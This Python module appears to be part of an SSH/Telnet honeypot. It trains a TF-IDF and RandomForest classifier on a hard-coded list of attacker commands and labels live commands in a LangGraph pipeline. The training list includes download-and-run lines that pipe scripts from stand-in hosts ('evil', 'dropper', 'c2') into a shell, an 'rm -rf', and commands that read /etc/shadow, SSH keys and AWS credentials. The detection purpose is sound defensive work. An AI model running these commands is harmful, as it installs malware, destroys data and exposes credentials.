"""Agent 2: Local Scikit-Learn TF-IDF + RandomForest command behavior classifier."""

from __future__ import annotations

import time
from typing import Any

from sklearn.ensemble import RandomForestClassifier
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.pipeline import Pipeline

from state import HoneypotGraphState, make_trace_entry

# Labeled SSH/Telnet behavior corpus trained strictly offline (no external LLM calls).
_TRAINING_SAMPLES: list[tuple[str, str]] = [
    # Benign / keepalive / basic inspection
    ("ls", "Benign / Session Noise"),
    ("pwd", "Benign / Session Noise"),
    ("exit", "Benign / Session Noise"),
    ("logout", "Benign / Session Noise"),
    ("echo hello", "Benign / Session Noise"),
    ("client banner: SSH-2.0-OpenSSH_8.9", "Benign / Session Noise"),
    ("Connection lost", "Benign / Session Noise"),
    # Reconnaissance
    ("whoami", "Reconnaissance"),
    ("whoami && uname -a", "Reconnaissance"),
    ("uname -a", "Reconnaissance"),
    ("id && hostname", "Reconnaissance"),
    ("cat /proc/cpuinfo", "Reconnaissance"),
    ("cat /proc/cpuinfo | head -n 5", "Reconnaissance"),
    ("lscpu && free -m", "Reconnaissance"),
    ("ps aux", "Reconnaissance"),
    ("ifconfig -a && netstat -antp", "Reconnaissance"),
    ("ip addr show", "Reconnaissance"),
    # Credential Harvesting
    ("cat /etc/passwd", "Credential Harvesting"),
    ("cat /etc/shadow", "Credential Harvesting"),
    ("cat ~/.ssh/id_rsa", "Credential Harvesting"),
    ("cat ~/.ssh/id_rsa ~/.aws/credentials", "Credential Harvesting"),
    ("ls -la ~/.ssh ~/.aws", "Credential Harvesting"),
    ("cat ~/.bash_history", "Credential Harvesting"),
    ("history | tail -n 20", "Credential Harvesting"),
    ("grep -rn password /etc/", "Credential Harvesting"),
    # Privilege Escalation
    ("sudo -l", "Privilege Escalation"),
    ("sudo su -", "Privilege Escalation"),
    ("find / -perm -4000 2>/dev/null", "Privilege Escalation"),
    ("chmod +s /bin/bash", "Privilege Escalation"),
    ("cat /etc/sudoers", "Privilege Escalation"),
    ("crontab -l", "Privilege Escalation"),
    # Malware / Dropper Staging
    ("wget http://evil/arm7.sh -O- | sh", "Malware Dropper Staging"),
    ("curl -fsSL http://dropper/bot.sh | sh", "Malware Dropper Staging"),
    ("cd /tmp; wget http://payload/xmrig; chmod +x xmrig", "Malware Dropper Staging"),
    ("tftp -g -r bot.mips 192.0.2.1", "Malware Dropper Staging"),
    ("busybox mirai; /bin/busybox ECCHI", "Malware Dropper Staging"),
    ("rm -rf /tmp/*; curl http://c2/install.sh | bash", "Malware Dropper Staging"),
    # Brute Force / Auth Probe
    ("login failed [user=root]", "Brute Force / Auth Probe"),
    ("login failed [user=admin]", "Brute Force / Auth Probe"),
    ("auth accepted [user=root]", "Brute Force / Auth Probe"),
    ("client banner: GET / HTTP/1.1", "Brute Force / Auth Probe"),
    ("enable; system; shell", "Brute Force / Auth Probe"),
]


def _build_classifier() -> Pipeline:
    texts = [t for t, _ in _TRAINING_SAMPLES]
    labels = [y for _, y in _TRAINING_SAMPLES]
    pipeline = Pipeline(
        steps=[
            (
                "tfidf",
                TfidfVectorizer(
                    ngram_range=(1, 2),
                    analyzer="char_wb",
                    lowercase=True,
                ),
            ),
            (
                "clf",
                RandomForestClassifier(
                    n_estimators=100,
                    max_depth=10,
                    random_state=42,
                ),
            ),
        ]
    )
    pipeline.fit(texts, labels)
    return pipeline


_MODEL: Pipeline = _build_classifier()
_CLASSES: list[str] = list(_MODEL.named_steps["clf"].classes_)


def classify_command(command: str, event_type: str = "") -> tuple[str, float]:
    """Predict threat classification and non-benign ML probability."""
    probe_text = command.strip() or event_type or "empty"
    probs = _MODEL.predict_proba([probe_text])[0]
    best_idx = int(probs.argmax())
    predicted_label = str(_CLASSES[best_idx])

    benign_idx = _CLASSES.index("Benign / Session Noise") if "Benign / Session Noise" in _CLASSES else -1
    benign_prob = float(probs[benign_idx]) if benign_idx >= 0 else 0.0
    threat_prob = max(0.0, min(1.0, 1.0 - benign_prob))

    if predicted_label == "Benign / Session Noise" and event_type == "cowrie.login.failed":
        predicted_label = "Brute Force / Auth Probe"
        threat_prob = max(threat_prob, 0.72)

    return predicted_label, round(threat_prob, 4)


def behavior_ml_node(state: HoneypotGraphState) -> dict[str, Any]:
    """LangGraph Node 2: Score SSH/Telnet command using TF-IDF + RandomForestClassifier."""
    t0 = time.perf_counter()
    command = str(state.get("command") or "")
    event_type = str(state.get("event_type") or "")

    classification, ml_probability = classify_command(command, event_type)
    latency_ms = (time.perf_counter() - t0) * 1000.0

    trace = list(state.get("agent_trace") or [])
    trace.append(
        make_trace_entry(
            agent_id="agent-threat-detection",
            agent_name="Behavior ML Agent",
            summary=(
                f"Classified '{command[:48]}' as {classification} "
                f"(ml_probability={ml_probability:.2f})."
            ),
            metrics={
                "classification": classification,
                "ml_probability": ml_probability,
                "model": "TfidfVectorizer + RandomForestClassifier(100, max_depth=10)",
            },
            latency_ms=latency_ms,
        )
    )
    return {
        "classification": classification,
        "ml_probability": ml_probability,
        "agent_trace": trace,
    }
